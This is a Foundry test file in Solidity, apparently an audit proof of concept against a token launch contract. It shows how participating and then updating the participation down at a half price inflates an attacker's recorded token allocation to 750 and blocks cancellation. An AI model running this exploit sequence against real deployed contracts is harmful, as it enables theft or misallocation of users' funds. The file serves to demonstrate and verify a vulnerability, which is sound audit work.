// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Types.sol";
import "../../src/Launch.sol";

contract Exploit_175_L01_r2 is ExhibitHarness {
    address internal attacker = address(0xA11CE);
    bytes32 internal attackerUserId = keccak256("attacker-user");
    bytes32 internal newParticipationId = keccak256("attacker-new-participation");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(attacker);

        _setupGroupWithHalfPrice();
        _fundAttacker();
        _participate();
        _updateDown();

        uint256 recorded = launch.getUserTokensByLaunchGroup(testLaunchGroupId, attackerUserId);
        assertEq(recorded, 750 * 10 ** launch.tokenDecimals(), "userTokenAmount should be inflated to 750");

        _assertCancelBlocked();
    }

    function _setupGroupWithHalfPrice() private {
        _setupLaunchGroup();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true})
        );
    }

    function _fundAttacker() private {
        vm.prank(admin.addr);
        currency.transfer(attacker, 1000 * 10 ** launch.tokenDecimals());
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: attackerUserId,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), 500 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateDown() private {
        UpdateParticipationRequest memory up = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: newParticipationId,
            userId: attackerUserId,
            userAddress: attacker,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory upSig = _signRequest(abi.encode(up));

        vm.prank(attacker);
        launch.updateParticipation(up, upSig);
    }

    function _assertCancelBlocked() private {
        CancelParticipationRequest memory cancelReq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: newParticipationId,
            userId: attackerUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        vm.expectRevert();
        vm.prank(attacker);
        launch.cancelParticipation(cancelReq, cancelSig);
    }
}
